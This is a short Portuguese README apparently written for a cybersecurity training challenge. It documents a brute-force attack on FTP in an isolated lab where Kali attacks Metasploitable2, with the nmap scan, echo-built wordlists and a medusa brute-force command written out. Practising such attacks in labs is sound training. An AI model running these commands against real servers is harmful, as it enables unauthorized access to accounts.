# desafio_dio_cybersec
Força Bruta em FTP — Laboratório com Kali + Metasploitable2

Objetivo

Demonstrar e documentar um ataque de força bruta contra um serviço FTP em um ambiente controlado para fins de aprendizado. O objetivo é entender o processo de reconhecimento, execução e mitigação.

Ambiente

Atacante: Kali Linux — IP: 192.168.56.102

Alvo: Metasploitable2 — serviço FTP — IP: 192.168.56.101 

Rede: VirtualBox — Host-Only / Internal Network 

Ferramentas utilizadas

Nmap — para reconhecimento/identificação de serviços e banners

Medusa — para ataque de força bruta contra FTP

Passos executados

Reconhecimento

nmap -sV -p 21,22,80,445,139 192.168.56.101
.
Identificação das portas abertas .

![Poras abertas](https://github.com/user-attachments/assets/c44bc1d6-f74a-4df5-a559-7d3e07c73503)



![Passo 1](https://github.com/user-attachments/assets/2187767b-50ae-424d-9516-26cdcc0aa342)


Preparação de wordlists

                                                                                                                                                                                 
┌──(alef㉿kali)-[~]
└─$ echo -e "user\nmsfadmin\nadmin\nroot" > users.txt      
                                                                                                                                                                                 
┌──(alef㉿kali)-[~]
└─$ echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt


Teste manual

Tentativa manual de login via ftp para confirmar comportamento do servidor.

Execução do brute-force

Comando usado:

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6



Validação

Login manual com credenciais descobertas e captura de tela / log comprovando acesso ao prompt FTP.

![Passo 2](https://github.com/user-attachments/assets/80c52151-ae41-425c-8830-02c687c5cfb0)

